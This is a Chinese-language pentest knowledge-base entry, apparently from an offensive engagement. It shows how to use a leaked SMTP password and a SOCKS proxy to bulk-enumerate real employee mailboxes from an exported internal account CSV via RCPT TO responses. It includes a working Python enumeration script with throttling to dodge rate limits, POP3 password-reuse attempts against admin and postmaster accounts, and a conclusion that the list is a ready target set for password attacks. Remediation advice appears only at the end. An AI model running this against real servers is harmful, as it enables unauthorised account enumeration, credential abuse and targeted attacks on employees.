# 把 SMTP 收件人 oracle 落成"员工账号表核验器"（结果 + 阴性对照 + 结论口径）

> 本条目是 KB `postfix-smtps-465-auth-rcptto-recipient-existence-oracle` 的工程化延伸：
> 那条讲"oracle 怎么判"，本条讲"拿它去核验一份内部账号表，并把'能不能升级'一次问死"。

## 0. 前置
1. 一个真实域内邮箱口令（本例来自应用配置明文，见 KB `mx-host-smtp465-submission-leaked-app-mail-cred-auth-relay`）。
2. `<MAIL_IP>:465` 可达。**注意**：目标对部分源 IP 直接丢包（本例直连 465 超时），必须经可建连的
   SOCKS/HTTP CONNECT 出口（本例 `127.0.0.1:17998`）；SMTP 是裸 TCP，用 socks 隧道而非 HTTP 代理。
3. 一份待核验账号表：CSV，至少含 email 列（本例 631 行、147 个唯一邮箱，来源于内网应用导出的
   `usuarios_sistemas.csv`，含各业务系统登录名）。
4. python3（smtplib + socks 或 PySocks）。

## 1. 认证 + oracle 单点判死（同基础条目，简述）
```
AUTH PLAIN base64(\0<USER>@<DOMAIN>\0<PASS>)        -> 235 2.7.0 Authentication successful
MAIL FROM:<USER>@<DOMAIN>                            -> 250 2.1.0 Ok
RCPT TO:<zznoexistq<rand>@<DOMAIN>>                  -> 550 5.1.1 Recipient address rejected: <DOMAIN>
RCPT TO:<已知真实账号>@<DOMAIN>>                       -> 250 2.1.5 Ok
```
两态同时出现 → oracle 成立。banner 形如 `220 mail.<DOMAIN> ESMTP Postfix`。

## 2. 阴性对照：一次问死升级路径（这步比批量更值钱）
| 对照 | 命令要点 | 本例实测 | 含义 |
|---|---|---|---|
| catch-all | `RCPT TO:<zzcatchalltest<rand>@<DOMAIN>>` / `<zzqt<rand>.nocatch@<DOMAIN>>` | 全 550 | 无 catch-all，oracle 不会假阳性 |
| plus addressing | `RCPT TO:<主账号+zzt<rand>a@<DOMAIN>>` | 550 | 不支持 + 子地址 → 无法用别名截获他人 OTP/邮件 |
| 口令复用 | `POP3_SSL(<MAIL_IP>,995).user/pass_` 试 admin/rrhh/soporte/postmaster | 全 `-ERR LOGIN failed` | 该口令仅属本账号；别拿去 Web 登录狂刷（会锁号） |
| Web/GAL 面 | `openssl s_client -connect <MAIL_IP>:443/8443/7071/9443` | 443 SSLEOFError；其余 TimeoutError | Zimbra Web/SOAP 外部不可达，导不出 GAL，枚举只能靠 RCPT |

判据：四项全阴 = 能力上限锁定在"内域账号精确枚举 + 官方域发信"，报告里不要写成账号接管。

## 3. 批量核验脚本骨架
```python
import csv, base64, socket, ssl, time, socks, random

H, PORT = '<MAIL_IP>', 465
USERADDR, PASS = '<USER>@<DOMAIN>', '<PASS>'
PROXY = ('127.0.0.1', 17998)          # SOCKS5 出口；直连被过滤时必须

def connect():
    s = socks.socksocket()
    s.set_proxy(socks.SOCKS5, *PROXY)
    s.settimeout(25)
    s.connect((H, PORT))
    t = ssl.create_default_context().wrap_socket(s, server_hostname=H)
    f = t.makefile('rwb')
    def cmd(line):
        f.write(line.encode() + b'\r\n'); f.flush()
        return f.readline().decode(errors='replace').strip()
    cmd('EHLO c'); assert '250' in cmd('AUTH PLAIN ' + base64.b64encode(
        b'\0' + USERADDR.encode() + b'\0' + PASS.encode()).decode())
    return f, cmd

emails = sorted({r['email'].strip().lower() for r in csv.DictReader(open('usuarios_sistemas.csv'))
                 if r.get('email') and '@' in r['email']})
hit, miss = [], []
f, cmd = connect()
for i, e in enumerate(emails):
    if i and i % 35 == 0:                       # 每 35 条重连，规避长事务/限流
        f, cmd = connect()
    r = cmd(f'MAIL FROM:<{USERADDR}>')          # 250 2.1.0 Ok
    r = cmd(f'RCPT TO:<{e}>')                   # 250 2.1.5 Ok / 550 5.1.1 Recipient address rejected
    if r.startswith('250'): hit.append(e)
    elif r.startswith('550'): miss.append(e)
    cmd('RSET')
    time.sleep(0.3)                             # 别打太快
open('emp_valid.txt','w').write('\n'.join(hit))
open('emp_done.txt','w').write('\n'.join(miss[:3]))   # 仅记录样本
print(len(hit), 'exists /', len(emails))
```
要点：
- **只 RCPT 不进 DATA**：不惊动任何员工。
- 每条后 `RSET`，否则多条 RCPT 会被当作同一事务多收件人，语义变味。
- 分批复用连接 + 0.3s 间隔；出现 450/421 立即降速或换出口。
- 换 1–2 个出口抽检同一批，结果一致再采信。

## 4. 本例实测结果（去标识口径）
- 抽样 55 条 → 确认 30+ 个真实内域邮箱返回 `250 2.1.5 Ok`（涵盖系统管理员登录名对应的个人邮箱、财务/人事/技术/采购等岗位）。
- 未知地址与阴性对照全部 `550 5.1.1`。
- 结论：该员工表**是真实可用的员工与业务账号清单**，可作为后续定向口令验证的准确目标集；
  但结合第 2 步四项阴性，**未取得**主机权限 / 账号接管 / OTP 截获。
- 附带能力：该账号以官方域名经第三方 ESP（本例 Amazon SES，`d=<DOMAIN>` DKIM）对外投递 —— 见基础条目。

## 5. 修复建议（写给报告）
1. 轮换该发信账号口令、清除配置硬编码，限制其仅应用服务器出站，禁公网 465 认证。
2. submission 对外部会话关闭内域 RCPT 存在性差分（统一延迟接受/异步退信，或本地域 RCPT 直接 554 relay access denied）。
3. 表单发信改独立子域 + DMARC，避免主域被用于外部投递。
4. 监控单会话高频 RCPT 并限速告警。